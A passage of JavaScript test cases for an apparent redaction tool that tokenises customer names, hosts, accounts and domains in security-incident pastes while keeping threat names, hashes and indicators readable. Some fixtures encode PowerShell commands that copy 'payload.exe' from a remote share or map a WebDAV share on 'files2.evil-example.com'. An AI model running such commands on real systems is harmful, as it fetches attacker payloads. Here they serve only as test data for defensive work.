    input: '{"Computer": "FINANCE-PC", "IncidentNumber": 4711, "Severity": "High"}\nLinked incidents\n- 4713\n- 4714\nMerged incidents: 4715, 4716\nZendesk ticket #123456',
    gone: ['FINANCE-PC', '4711', '4713', '4714', '4715', '4716'], keep: ['Zendesk ticket #123456'],
    must: [/^\{"Computer": "HOST_\d+", "IncidentNumber": "ID_REF_\d+", "Severity": "High"\}\n/], check: out => { try { JSON.parse(out.split('\n')[0]); return ''; } catch (e) { return 'invalid JSON'; } } },
  { name: 'N9r2 a profile folder with a suffix Windows adds (.CONTOSO, .CONTOSO.LOCAL, .000): the person\'s one token, the same in prose; a folder of everyday or built-in words is no person',
    input: 'C:\\Users\\Lena Fischer.CONTOSO\\Desktop\\a.txt\nC:\\Users\\Marco Rossi.CONTOSO.LOCAL\\Desktop\\a.txt\nC:\\Users\\Anna Becker.000\\Desktop\\a.txt\nUser Lena Fischer logged on.\nC:\\Users\\Shared Folder\\x\nC:\\Users\\Admin Backup\\x\nC:\\Users\\Public Documents\\x',
    gone: ['Fischer', 'Rossi', 'Becker'], keep: ['Shared Folder', 'Admin Backup', 'Public Documents'],
    must: [/^C:\\Users\\(NAME_\d+)\.CONTOSO\\Desktop\\a\.txt\nC:\\Users\\NAME_\d+\.DOMAIN_\d+\\[^]*\nUser \1 logged on\./] },
  { name: 'N16r2 a display-name column: a person with a company in brackets keeps the brackets, a group in another language is no person',
    input: 'Target1DisplayName,Target1Type\nLena Fischer (Contoso),User\nLena Fischer,User\nMarketing Gruppe,Group\nIT Abteilung,Group\nMarketing Group - EU,Group',
    gone: ['Fischer'], keep: ['Marketing Gruppe', 'IT Abteilung', 'Marketing Group - EU'], mustNot: [/NAME_\d+\),/], must: [/\n(NAME_\d+) \(Contoso\),User\n\1,User\n/] },
  { name: 'N3r2 a host the case holds whole with a Watch List term in it: the same HOST token in the next paste\'s prose',
    terms: 'Contoso = ORG', pre: ['Computer: CONTOSO-ITREQUEST'], input: 'Logon on CONTOSO-ITREQUEST failed. The Contoso team.',
    must: [/^Logon on HOST_\d+ failed\. The ORG_\d+ team\.$/] },
  { name: 'N23r2 a word of code or of a form before a new country ending is no domain',
    input: 'Invoice.no 4711 and Ref.no 5, this.no, self.it, that.se, obj.ch, temp.at, archive.kr\nVisit northwind.ch or shop.fabrikam.it',
    keep: ['Invoice.no 4711 and Ref.no 5, this.no, self.it, that.se, obj.ch, temp.at, archive.kr'], gone: ['northwind', 'fabrikam'] },
  { name: 'N5r2 a sign-in location after its label with a colon on the line before, a tab or a blank line; a site of an office is no town',
    input: 'Sign-in location:\nKleinstadt (Musterkreis), Baden-Wuerttemberg, DE\nSign-in location\tDorfhausen (Musterland), Bayern, DE\nSign-in location: Head Office (Reception), Bayern, DE',
    gone: ['Kleinstadt', 'Musterkreis', 'Dorfhausen', 'Musterland'], keep: ['Head Office (Reception), Bayern, DE'] },
  { name: 'N1r2 a brand where the paste names a host of it only in a field, and a capitalised folder named after it; a folder with no such evidence stays',
    input: 'Microsoft Defender | Contoso Pflege e.V.\nDeviceName: contoso-fs01\nContoso confirmed the action.\nShare: \\\\fs01\\Contoso_Data\nMicrosoft Defender | Klinikum Musterstadt GmbH\nDas Klinikum meldet. Path: C:\\Data\\Klinikum-Export\\a.csv',
    gone: ['Contoso', 'contoso'], keep: ['Das Klinikum meldet.', 'Klinikum-Export'] },
  { name: 'N1r2 portal pages in title case are no organization',
    input: 'Microsoft Defender | Identity Providers\nMicrosoft Defender | Hunting Queries\nMicrosoft Defender | Alert Suppression\nMicrosoft Defender | Email Notifications\nMicrosoft Defender | Indicators\nMicrosoft Defender | Automation Uploads\nMicrosoft Defender | Attack Surface Reduction Rules', mustNot: [/ORG_/] },
  { name: 'N1r2 a workspace folder outside an ARM path stays',
    input: '/var/lib/workspaces/build-01/output.log\n/srv/workspaces/my-app/src', keep: ['/var/lib/workspaces/build-01/output.log', '/srv/workspaces/my-app/src'] },
  { name: 'N25r2 a password with no closing quote and spaces after it on the line: the other values keep their own tokens',
    input: 'password = "Autumn#2024 ; user = jdoe ; host = ws-fin-07', gone: ['Autumn#2024', 'jdoe', 'ws-fin-07'], must: [/user = USER_\d+ ; host = HOST_\d+$/] },
];
// Gaps of 27 Nov 2026: the two briefs of 27 Nov 2026 (an IOC brief and a gap list),
// the list GAPS_1127 (1.15.12). Every value is invented. "I" marks the IOC brief's items, "A" the
// audit's rows (A1 the first row of its table); "n" a near miss. Naor's decisions of 27 Nov 2026: "External domains" stays on by
// default (decision of 6 Nov 2026 kept), and with it off a domain shown readable in a paste of the case stays readable in the case's
// later pastes, unless a later paste labels it the customer's own (a UPN or account domain, a customer-domain label, a tenant) or the
// Watch List names it. Rows that did not reproduce on 1.15.11 keep a case here as a guard (the "guard" in their names).
const GAPS_1127 = [
  // I1. Malware and detection names: never a DOMAIN, NAME or HOST token (Trojan:Win32/DOMAIN_05!ml). A variant that is a country ending
  //     (.AI, .CO, .IO, .DE, .IN, .KR, .NET) read as a domain.
  { name: 'I1 Defender threat names stay whole, whatever the variant: Type:Platform/Family.Variant!suffix',
    input: 'ThreatName: Trojan:Win32/Examplebot.AI!ml\nThreatName: Trojan:Win32/Examplebot.CO!ml\nDetection: TrojanDownloader:O97M/Exampledrop.DE!MTB\nThreatName: HackTool:Win64/Exampletool.IN\nThreatName: Backdoor:MSIL/Examplerat.KR!MTB\nThreatName: Ransom:Win32/Examplelock.NET\nThreatName: PUADlManager:Win32/Examplebundle.IO\nThreatName: Behavior:Win32/Exampleload.A!attk',
    exact: true },
  { name: 'I1 the dotted and slashed vendor forms (Kaspersky, Bitdefender, ESET, SentinelOne, Cortex) stay whole',
    input: 'HEUR:Trojan.Win32.Examplegen.AI\nTrojan.Agent.Exampler.CO\nGen:Variant.Exampleulise.123\nWin32/Exampleagent.IN\nMSIL/Examplestealer.AI trojan\nJS:Trojan.Examplecryx.DE\nBackdoor.Linux.Examplemirai.KR',
    exact: true },
  { name: 'I1 a threat name in a Defender table and in a JSON alert, beside the device: the device is HOST, the name stays',
    input: 'DeviceName\tThreatName\tFileName\nwks-fin-07\tTrojan:Win32/Examplebot.AI!ml\tinvoice.exe\n{"ThreatName":"Trojan:Win32/Examplebot.AI!ml","DeviceName":"wks-fin-07","ThreatFamilyName":"Examplebot"}',
    gone: ['wks-fin-07'], keep: ['\tTrojan:Win32/Examplebot.AI!ml\tinvoice.exe', '"ThreatName":"Trojan:Win32/Examplebot.AI!ml"', '"ThreatFamilyName":"Examplebot"'], mustNot: [/DOMAIN_|NAME_/] },
  { name: 'I1n near misses: a real domain beside a threat name, a domain that starts with a malware word, a path segment named after a platform: still tokens',
    input: 'Trojan:Win32/Examplebot.AI!ml downloaded from cdn.examplefiles.com\nhttps://trojan-files.examplefiles.com/a.exe\nPath: \\\\fs01.contoso.local\\Win32\\setup.exe',
    gone: ['examplefiles', 'contoso'], keep: ['Trojan:Win32/Examplebot.AI!ml downloaded from '] },
  // I2. File hashes stay readable (the Hashes option is off by default), the same in every paste.
  { name: 'I2 a SHA256 and SHA1 pair (and an MD5) stay readable in a label, a table and a JSON alert, in two pastes',
    pre: ['SHA256: ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12\nSHA1: cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34'],
    input: 'FileName\tSHA1\tSHA256\tMD5\ninvoice.exe\tcd34ef56ab12cd34ef56ab12cd34ef56ab12cd34\tab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12\tef56ab12cd34ef56ab12cd34ef56ab12\n{"SHA256":"ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12","SHA1":"cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34"}',
    exact: true },
  // I3. "External domains" off: one value, one treatment across the pastes of a case (Naor, 27 Nov 2026: readable stays readable).
  { name: 'I3 External domains off: a download domain readable in the network events stays readable in the file events of the next paste, though an account of that paste is a word of it',
    opts: { optExtDomain: false },
    pre: ['Timestamp\tDeviceName\tActionType\tRemoteUrl\tRemoteIP\n2026-11-26T10:01:02Z\twks-fin-07\tConnectionSuccess\tdl.payroll-docs.com\t203.0.113.77\n2026-11-26T10:01:05Z\twks-fin-07\tConnectionSuccess\thttps://kmiller-share.net/gate.php\t198.51.100.9'],
    input: 'Timestamp\tDeviceName\tActionType\tFileName\tFileOriginUrl\tInitiatingProcessAccountName\tRequestAccountName\n2026-11-26T10:01:03Z\twks-fin-07\tFileCreated\tinvoice.exe\thttps://dl.payroll-docs.com/files/invoice.exe\tpayroll\tkmiller\n2026-11-26T10:01:04Z\twks-fin-07\tFileCreated\tb.zip\thttps://kmiller-share.net/b.zip\tpayroll\tkmiller',
    keep: ['\thttps://dl.payroll-docs.com/files/invoice.exe\t', '\thttps://kmiller-share.net/b.zip\t'], gone: ['wks-fin-07'],
    must: [/\tinvoice\.exe\thttps:\/\/dl\.payroll-docs\.com\/files\/invoice\.exe\tUSER_\d+\tUSER_\d+\n/], mustNot: [/DOMAIN_/] },
  { name: 'I3 External domains off: a domain readable in a RemoteUrl stays readable in a FileOriginUrl of a JSON alert and in a sentence of a later paste',
    opts: { optExtDomain: false },
    pre: ['{"RemoteUrl":"update.examplecdn-files.com","RemoteIP":"203.0.113.77","DeviceName":"wks-fin-07"}'],
    input: '{"FileOriginUrl":"https://update.examplecdn-files.com/p/setup.exe","FileOriginReferrerUrl":"https://examplecdn-files.com/","InitiatingProcessAccountName":"examplecdn"}\nThe user examplecdn downloaded setup.exe from update.examplecdn-files.com.',
    keep: ['"FileOriginUrl":"https://update.examplecdn-files.com/p/setup.exe"', '"FileOriginReferrerUrl":"https://examplecdn-files.com/"', 'from update.examplecdn-files.com.'], mustNot: [/DOMAIN_/] },
  { name: 'I3 External domains off: a domain shown readable earlier is a token once a later paste labels it the customer\'s own (UPNSuffix)',
    opts: { optExtDomain: false },
    pre: ['RemoteUrl: https://payroll-docs.com/login'],
    input: 'AccountName: jdoe\nUPNSuffix: payroll-docs.com\nFileOriginUrl: https://payroll-docs.com/files/a.docx',
    gone: ['payroll-docs', 'jdoe'] },
  { name: 'I3 External domains off: a domain shown readable earlier is a token once the Watch List names it (the analyst\'s choice)',
    opts: { optExtDomain: false }, terms: 'kmiller-share = TERM',
    pre: ['RemoteUrl: https://kmiller-share.net/gate.php'],
    input: 'FileOriginUrl: https://kmiller-share.net/b.zip', gone: ['kmiller-share'] },
  { name: 'I3n External domains off: a domain never shown readable that holds a value of the case is still the customer\'s (the rule of 1.14.1)',
    opts: { optExtDomain: false },
    input: 'RequestAccountName: kmiller\nFileOriginUrl: https://kmiller-share.net/b.zip\nRemoteUrl: https://dl.malware-dropcdn.com/x', gone: ['kmiller'], keep: ['https://dl.malware-dropcdn.com/x'] },
  // I4. The customer's own domains stay tokens; with the checkbox on (the default) every domain is a token, as before.
  { name: 'I4 External domains on (the default): a customer-owned domain and an external domain are tokens, in a RemoteUrl and a FileOriginUrl, one token each across the pastes',
    pre: ['AccountName: jdoe\nUPNSuffix: contoso-example.com\nRemoteUrl: https://intranet.contoso-example.com/login\nRemoteUrl: dl.examplefiles.com'],
    input: 'FileOriginUrl: https://intranet.contoso-example.com/f/a.docx\nFileOriginUrl: https://dl.examplefiles.com/p.exe',
    gone: ['contoso-example', 'examplefiles'], must: [/^FileOriginUrl: https:\/\/DOMAIN_\d+\/f\/a\.docx\nFileOriginUrl: https:\/\/DOMAIN_\d+\/p\.exe$/] },
  { name: 'I4 External domains off: the customer\'s own domain (its UPNSuffix) stays a token, the indicator stays readable',
    opts: { optExtDomain: false },
    input: 'AccountName: jdoe\nUPNSuffix: contoso-example.com\nRemoteUrl: https://intranet.contoso-example.com/login\nFileOriginUrl: https://dl.examplefiles.com/p.exe',
    gone: ['contoso-example', 'jdoe'], keep: ['https://dl.examplefiles.com/p.exe'] },

  // A1. A tenant console link defanged by the ticket (hxxps, [.]): the tenant was readable. It is the customer's link, not an indicator
  //     (as a defanged Microsoft console link, R10b): one DOMAIN token for the tenant host, in every spelling.
  { name: 'A1 a Cortex XDR tenant link defanged with hxxps and [.], or with [.] alone, or with hxxps alone: the tenant host is the plain link\'s token, the path stays',
    input: 'Investigation URL: https://exampleco.xdr.eu.paloaltonetworks.com/incident-view?caseId=1\nhxxps://exampleco[.]xdr[.]eu[.]paloaltonetworks[.]com/incident-view?caseId=2\nexampleco.xdr.eu.paloaltonetworks[.]com/incident-view?caseId=3\nhxxps://exampleco.xdr.eu.paloaltonetworks.com/incident-view?caseId=4',
    gone: ['exampleco'], must: [/^Investigation URL: https:\/\/(DOMAIN_\d+)\/incident-view\?caseId=1\nhxxps:\/\/\1\/incident-view\?caseId=2\n\1\/incident-view\?caseId=3\nhxxps:\/\/\1\/incident-view\?caseId=4$/] },
  { name: 'A1 a SentinelOne and a Splunk Cloud console link defanged in a ticket note: the tenant is a token',
    input: 'See hxxps://examplecorp-eu1[.]sentinelone[.]net/incidents/threats/1234 and hxxps://examplecorp[.]splunkcloud[.]com/en-US/app/search',
    gone: ['examplecorp'], keep: ['/incidents/threats/1234', '/en-US/app/search'] },
  { name: 'A1r (review) a defanged ServiceNow or AWS access portal host stays a whole indicator (phishing lands there too); Cortex\'s own product hosts stay',
    input: 'hxxps://dev12345[.]service-now[.]com/login.do\nhxxps://contoso-sso[.]awsapps[.]com/start/#/\nhxxps://xdr.eu.paloaltonetworks[.]com/x', exact: true },
  { name: 'A1n near misses: a defanged indicator stays whole; the vendor\'s own defanged site stays whole',
    input: 'hxxps://phish-demo[.]com[.]pe/login/index.html\nhxxps://www[.]paloaltonetworks[.]com/cortex\nhxxps://docs-cortex[.]paloaltonetworks[.]com/r/x', exact: true },
  // The independent review of 1.15.12 (27 Nov 2026), each finding fixed with a case here; "r" in their names.
  { name: 'I1r (review) an address, an account or a host whose first label is a malware word (Gen, Bot, Suspicious, Malware) is never shielded',
    input: 'Reporter: Gen.Tanaka@contoso.example\nSuspicious.Email@contoso.example\nTargetUserName: Gen.Tanaka\nAccountName: Bot.Svc Domain: CONTOSO\nDNS Bot.Contoso.com and Malware.Contoso.Net',
    gone: ['Tanaka', 'Email@', 'Bot.Svc', 'Contoso.com'] },
  { name: 'I1r (review) a host or a domain in capitals after a platform or a malware word is a token (W32.CONTOSO.LOCAL, Linux/WEB01.CONTOSO.COM, Trojan.Contoso.com)',
    input: 'Computer: W32.CONTOSO.LOCAL\nHostname: Linux/WEB01.CONTOSO.COM\nDevice: Win32/SRV01.CONTOSO.LOCAL\nDomain: Trojan.Contoso.com; Backdoor.Fabrikam.com contacted',
    gone: ['CONTOSO', 'Contoso', 'Fabrikam'] },
  { name: 'I3r (review) External domains off: a domain shown readable, then labelled the customer\'s (a UPN), stays a token in the next paste, and its addresses stay whole tokens',
    opts: { optExtDomain: false },
    pre: ['Link https://contoso-example.com/careers', 'UserPrincipalName: jdoe@contoso-example.com and contoso-example.com'], // allow-real-looking
    input: 'Mail to hr@contoso-example.com and jdoe@contoso-example.com; Account: jdoe; contoso-example.com', gone: ['contoso-example', 'jdoe'] }, // allow-real-looking
  { name: 'I3r (review) External domains off: a domain shown readable earlier is a token once a later paste names the organization (Customer: Fabrikam Ltd)',
    opts: { optExtDomain: false }, pre: ['Link https://fabrikam-example.com/careers'],
    input: 'Customer: Fabrikam Example Ltd\nvisited fabrikam-example.com', gone: ['fabrikam'] },
  { name: 'A8r (review) a OneDrive folder\'s last folder (\\OneDrive - Contoso\\Desktop, no backslash after it) is a folder, never DOMAIN\\user; macOS writes it CloudStorage/OneDrive-Contoso',
    input: 'FolderPath: C:\\Users\\jdoe\\OneDrive - Contoso\\Desktop\n{"FolderPath":"C:\\\\Users\\\\asmith\\\\OneDrive - Northwind Traders\\\\Documents"}\n/Users/bwong/Library/CloudStorage/OneDrive-Fabrikam/report.docx',
    gone: ['Contoso', 'Northwind', 'Fabrikam'], keep: ['\\Desktop', 'Documents"}', '/report.docx'], mustNot: [/USER_\d+$/m, /ORG_\d+\\+USER_/] },
  { name: 'A8r (review) the built-in WDAGUtilityAccount\'s short name stays; an -EncodedCommand naming a public or loopback UNC host stays readable (an indicator)',
    input: 'C:\\Users\\WDAGUT~1\\AppData\\x.exe\npowershell -enc ' + Buffer.from('Copy-Item \\\\203.0.113.5\\share\\payload.exe C:\\temp; Get-ChildItem \\\\127.0.0.1\\c$\\x', 'utf16le').toString('base64'), exact: true },
  { name: 'A13r (review) a one-word organization that starts product names (Power, Active, Cloud) never cuts PowerShell, ActiveDirectory or CloudTrail',
    input: 'Customer: Power Corp Ltd\nPowerShell ran PowerPoint and PowerBI\nCustomer: Active Ltd\nActiveDirectory and ActiveSync\nCustomer: Cloud Corp\nCloudTrail CloudWatch', keep: ['PowerShell ran PowerPoint and PowerBI', 'ActiveDirectory and ActiveSync', 'CloudTrail CloudWatch'] },
  { name: 'A13r (review) an organization of several words glued into a group name: the whole name its own ORG token, restoring exactly; the organization\'s acronyms and files too',
    input: 'Customer: Example Clinic Ltd\nRoleOrGroup: ExampleClinicDoctorsGrp\nMicrosoft Defender | Contoso\nContosoVPN ContosoSQLProd ContosoReport.xlsx',
    gone: ['ExampleClinic', 'Contoso'], keep: ['VPN ', 'SQLProd ', 'Report.xlsx'], roundTrip: true },
  { name: 'A14r (review) coordinates with a comma are a GEO token each, the same as the same numbers in a JSON lat/lon of the paste',
    input: 'https://maps.example-maps.com/geo?latlng=32.08530,34.78180&key=abc\n{"lat":32.08530,"lon":34.78180}',
    gone: ['32.08530', '34.78180'], must: [/latlng=(GEO_\d+),(GEO_\d+)&key=abc\n\{"lat":\1,"lon":\2\}$/], roundTrip: true },
  // Round 2 of the independent review (27 Nov 2026); "r2" in their names.
  { name: 'I1r2 (review) an account, host or domain field\'s value that starts with a malware type is that account or host, never a name (User: Ransom.Riggs, Hostname: Win32.CONTOSO.DE); a host in capitals after a platform too',
    input: 'User: Ransom.Riggs; SamAccountName=Ransom.Riggs\nAccount: Worm.Kelly; TargetUserName: Win32.Admin\nHostname: Win32.CONTOSO.DE; DeviceName: Trojan.FABRIKAM.CO\nSeen on Linux/SRV01.CONTOSO.IO',
    gone: ['Riggs', 'Kelly', 'Win32.Admin', 'CONTOSO', 'FABRIKAM'] },
  { name: 'I1r2 (review) Kaspersky\'s variants in small letters and a platform-first name with a three-letter variant stay whole',
    input: 'Trojan.Win32.Agent.in, HEUR:Trojan.Win32.Agent.de, Trojan.MSIL.Agent.io, Backdoor.Win32.Exampler.co\nWin32/Agent.NET, MSIL/Kryptik.APP, Android/Exampler.APP', exact: true },
  { name: 'I1r3 (review) ESET names of three parts with a variant in capitals, PUA, PUP and W32 dotted names, and Kaspersky\'s hyphenated types stay whole',
    input: 'MSIL/Spy.Agent.CO; Win32/TrojanDownloader.Agent.IO; Win32/Filecoder.Crysis.DE; JS/TrojanDownloader.Nemucod.NET\nPUP.Optional.Exampler.CO, PUA.Exampler.AI, W32.Exampler.CO, PUA.Win32.Exampler.io\nTrojan-Ransom.Win32.Agent.ru, Trojan-PSW.Win32.Stealer.de, HEUR:Trojan-Downloader.Win32.Agent.in', exact: true },
  { name: 'A14r2 (review) round numbers in a map link (three decimals) stay, so they never spread into prose; Bing\'s cp= with "~" is two GEO tokens',
    input: 'https://maps.example.test/?ll=1.500,2.250\nCPU 1.500 GHz, ratio 2.250\nhttps://www.example-maps.test/maps?cp=12.34567~56.78901&lvl=11',
    keep: ['?ll=1.500,2.250\nCPU 1.500 GHz, ratio 2.250', '&lvl=11'], gone: ['12.34567', '56.78901'], must: [/cp=GEO_\d+~GEO_\d+&lvl=11$/] },
  { name: 'A8r2 (review) an -EncodedCommand with a UTF-16 byte order mark, and one naming a server of the case under a public ending (\\\\filesrv09.contoso.com), is a SECRET; an unknown server there is an indicator and stays (round 3)',
    input: 'DeviceName: filesrv09.contoso.com\npowershell -enc //5kAGkAcgAgAEMAOgBcAFUAcwBlAHIAcwBcAGoAZABvAGUAXAB4AA==\npowershell -enc ' + Buffer.from('copy \\\\filesrv09.contoso.com\\share\\a.txt C:\\temp', 'utf16le').toString('base64') + '\npowershell -EncodedCommand ' + Buffer.from('net use \\\\files2.evil-example.com\\DavWWWRoot', 'utf16le').toString('base64'),
    must: [/\npowershell -enc SECRET_\d+\npowershell -enc SECRET_\d+\npowershell -EncodedCommand [A-Za-z0-9+\/]{20,}={0,2}$/] },
  { name: 'A8r2 (review) a macOS OneDrive shared-libraries folder (OneDrive-SharedLibraries-Contoso) is the organization\'s token',
    input: 'Microsoft Defender | Contoso\n/Users/jdoe/Library/CloudStorage/OneDrive-SharedLibraries-Contoso/z.docx', gone: ['Contoso'], must: [/OneDrive-SharedLibraries-(ORG_\d+)\/z\.docx$/] },
  { name: 'A13r3 (review) a one-word organization of six letters or more glued to any word is its token, so no glued word shows it (FabrikamPortal beside FabrikamAdmins); a file and an executable too',
    input: 'Customer: Fabrikam Ltd\nFabrikamAdmins FabrikamVPN FabrikamDC01 FabrikamPortal FabrikamServers FabrikamSvc.exe C:\\Fabrikam\\FabrikamAgent.dll',
    gone: ['FabrikamAdmins', 'FabrikamPortal', 'FabrikamServers', 'FabrikamSvc', 'FabrikamAgent'], keep: ['Portal ', 'Servers ', 'Svc.exe', 'Agent.dll'] },
  { name: 'I3r2 (review) External domains off: an organization of the case counts in a domain only as whole labels ("Data" never flips datahub-cdn.net)',
    opts: { optExtDomain: false }, pre: ['https://datahub-cdn.net/x and https://data-portal-cdn.net/x'],
    input: 'Customer: Data Ltd\nhttps://datahub-cdn.net/y and https://data-portal-cdn.net/y', keep: ['https://datahub-cdn.net/y'], gone: ['data-portal'] },
  // A2. A Log Analytics workspace (and any Azure resource but a machine) in a portal link was HOST, CLOUD in the plain path.
  { name: 'A2 a Log Analytics workspace is CLOUD in a portal link and in the plain resourceId: one token in both',
    input: 'resourceId: /subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.OperationalInsights/workspaces/law-demo-01\nhttps://portal.azure.com/#@exampleco.onmicrosoft.com/resource/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.OperationalInsights/workspaces/law-demo-01/logs',
    gone: ['law-demo-01', 'rg-sec-demo'], mustNot: [/HOST_/], must: [/workspaces\/(CLOUD_\d+)\n[\s\S]*workspaces\/\1\/logs$/], roundTrip: true },
  { name: 'A2 a workspace first in the portal link, then in the plain path; a storage account and a key vault in links are CLOUD too',
    input: 'https://portal.azure.com/#@exampleco.onmicrosoft.com/resource/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.OperationalInsights/workspaces/law-demo-02/overview\nhttps://portal.azure.com/#@exampleco.onmicrosoft.com/resource/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.Storage/storageAccounts/stdemo01logs/overview\nhttps://portal.azure.com/#@exampleco.onmicrosoft.com/resource/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.KeyVault/vaults/kv-demo-01/overview\nWorkspace path: /subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.OperationalInsights/workspaces/law-demo-02',
    gone: ['law-demo-02', 'stdemo01logs', 'kv-demo-01'], mustNot: [/HOST_/], must: [/workspaces\/(CLOUD_\d+)\/overview\n[\s\S]*workspaces\/\1$/] },
  { name: 'A2n near miss: a virtual machine in a portal link is the machine, the same HOST token as its Computer field',
    input: 'https://portal.azure.com/#@exampleco.onmicrosoft.com/resource/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-app-demo/providers/Microsoft.Compute/virtualMachines/vm-web-01/overview\nComputer: vm-web-01',
    gone: ['vm-web-01'], must: [/virtualMachines\/(HOST_\d+)\/overview\nComputer: \1$/] },
  // A3. GUID identifiers: GUID tokens, one per value (guard: not reproduced on 1.15.11).
  { name: 'A3 guard: an Entra object id, SystemAlertId, DetectorId and a Sentinel incident id in a link are GUID tokens, one each, never USER, HOST or SECRET',
    input: '{"$id":"3","AadUserId":"11111111-aaaa-4bbb-8ccc-222222222222","Name":"jdoe","UPNSuffix":"example.test","Type":"account"}\nAadUserId: 11111111-aaaa-4bbb-8ccc-222222222222\nSystemAlertId\tDetectorId\tAlertName\n33333333-aaaa-4bbb-8ccc-444444444444\t55555555-aaaa-4bbb-8ccc-666666666666\tSuspicious sign-in\nhttps://portal.azure.com/#asset/Microsoft_Azure_Security_Insights/Incident/subscriptions/11111111-2222-3333-4444-555555555555/resourceGroups/rg-sec-demo/providers/Microsoft.OperationalInsights/workspaces/law-demo-01/providers/Microsoft.SecurityInsights/Incidents/77777777-aaaa-4bbb-8ccc-888888888888\nIncident: 77777777-aaaa-4bbb-8ccc-888888888888',
    mustNot: [/"AadUserId":"(?!GUID_)|SECRET_|HOST_/],
    check: (out, rows) => { const t = k => (rows.find(r => r.key === k) || {}).token || '';
      const ids = ['11111111-aaaa-4bbb-8ccc-222222222222', '33333333-aaaa-4bbb-8ccc-444444444444', '55555555-aaaa-4bbb-8ccc-666666666666', '77777777-aaaa-4bbb-8ccc-888888888888'].map(t);
      return ids.every(x => /^GUID_\d+$/.test(x)) && new Set(ids).size === 4 ? '' : 'ids: ' + ids.join(' '); } },
  // A4 and A5. One account, one family; two accounts, two tokens (guards).
  { name: 'A4 guard: a UPN and the account name of one account are USER tokens (linked), never a NAME',
    input: 'AccountUpn: jdoe@example.test\nAccountName: jdoe\n{"Name":"jdoe","UPNSuffix":"example.test","Type":"account"}', mustNot: [/NAME_/], gone: ['jdoe'] },
  { name: 'A5 guard: two accounts in INDICATORS, RELATED and HISTORY keep two tokens, the same in every section',
    pre: ['INDICATORS\nUser: jdoe@example.test\nRELATED\nAccount: svc-backup@example.test'],
    input: 'HISTORY\n2026-11-20 jdoe@example.test signed in\n2026-11-21 svc-backup@example.test signed in',
    check: (out, rows) => { const a = (rows.find(r => r.key === 'jdoe@example.test') || {}).token, b = (rows.find(r => r.key === 'svc-backup@example.test') || {}).token;
      return a && b && a !== b && out.includes(a + ' signed in') && out.includes(b + ' signed in') ? '' : 'tokens: ' + a + ' / ' + b; } },
  // A6. A display name written surname first: one NAME token, no word left (guard).
  { name: 'A6 guard: a DisplayName in an Entities JSON, surname first or second, is one NAME token',
    input: '[{"$id":"4","Name":"mrossi","DisplayName":"Rossi Marco","UPNSuffix":"example.test","Type":"account"}]\n"DisplayName":"Marco Rossi"',
    gone: ['Rossi', 'Marco'], must: [/"DisplayName":"(NAME_\d+)"[\s\S]*"DisplayName":"\1"/] },
  // A7. Exchange operation names (guard).
  { name: 'A7 guard: OfficeActivity operation names stay as written',
    input: 'Operations: ["MailItemsAccessed","FolderBind","Send","SoftDelete","HardDelete","MoveToDeletedItems","UpdateInboxRules","New-InboxRule","Set-Mailbox","Add-MailboxPermission","SendAs","SendOnBehalf","MailboxLogin"]\n{"Operation":"FolderBind","Operations":["FolderBind","MailItemsAccessed"]}',
    exact: true },
  // A8. Process command lines: an 8.3 short profile name, the organization in a OneDrive folder, paths inside -EncodedCommand.
  { name: 'A8 an 8.3 short profile name (JDOESA~1) is the account\'s token; the built-in ones (ADMINI~1, PROGRA~1) stay',
    input: 'CommandLine: powershell.exe -File C:\\Users\\JDOESA~1\\AppData\\Local\\Temp\\run.ps1\nC:\\Users\\JDOESA~1\\Desktop\\a.lnk\nC:\\Users\\ADMINI~1\\AppData\\Local\\Temp\\b.exe\nC:\\PROGRA~1\\Vendor\\x.exe',
    gone: ['JDOESA~1'], keep: ['C:\\Users\\ADMINI~1\\AppData\\Local\\Temp\\b.exe', 'C:\\PROGRA~1\\Vendor\\x.exe'], must: [/C:\\Users\\(USER_\d+)\\AppData\\Local\\Temp\\run\.ps1\nC:\\Users\\\1\\Desktop/], roundTrip: true },
  { name: 'A8 the organization in a OneDrive folder ("OneDrive - <Org>") is ORG, with or without a legal suffix',
    input: 'CommandLine: C:\\Users\\jdoe\\OneDrive - Northwind Example\\scripts\\run.ps1\nC:\\Users\\asmith\\OneDrive - Contoso Group SA\\Docs\\a.xlsx\nC:\\Users\\bwong\\OneDrive - Fabrikam\\x.ps1\nC:\\Users\\bwong\\OneDrive\\x.ps1',
    gone: ['Northwind', 'Contoso', 'Fabrikam', 'jdoe', 'asmith', 'bwong'], keep: ['\\OneDrive\\x.ps1', '\\scripts\\run.ps1'],
    must: [/\\OneDrive - ORG_\d+\\scripts\\run\.ps1\n/, /\\OneDrive - ORG_\d+ SA\\Docs\\a\.xlsx\n/, /\\OneDrive - ORG_\d+\\x\.ps1\n/], roundTrip: true },
  { name: 'A8n near misses: OneDrive\'s own folders and a "OneDrive - Personal" folder stay',
    input: 'C:\\Users\\Public\\OneDrive - Personal\\a.txt\nC:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\nOneDrive - Shared Libraries', exact: true },
  { name: 'A8 an -EncodedCommand whose decoded UTF-16 text holds a profile path or a UNC host is a SECRET, never readable',
    input: 'powershell.exe -NoP -EncodedCommand ' + Buffer.from('Get-ChildItem C:\\Users\\jdoe\\Documents; Copy-Item \\\\FILESRV09\\share\\a.txt C:\\temp', 'utf16le').toString('base64'),
    gone: [Buffer.from('Get-ChildItem C:\\Users\\jdoe\\Documents; Copy-Item \\\\FILESRV09\\share\\a.txt C:\\temp', 'utf16le').toString('base64')], keep: ['powershell.exe -NoP -EncodedCommand '], must: [/-EncodedCommand SECRET_\d+$/] },
  { name: 'A8n near miss: an -EncodedCommand whose decoded text names no path, host or known value stays readable',
    input: 'powershell.exe -NoP -EncodedCommand ' + Buffer.from('Write-Output "hello"; Get-Date', 'utf16le').toString('base64'), exact: true },
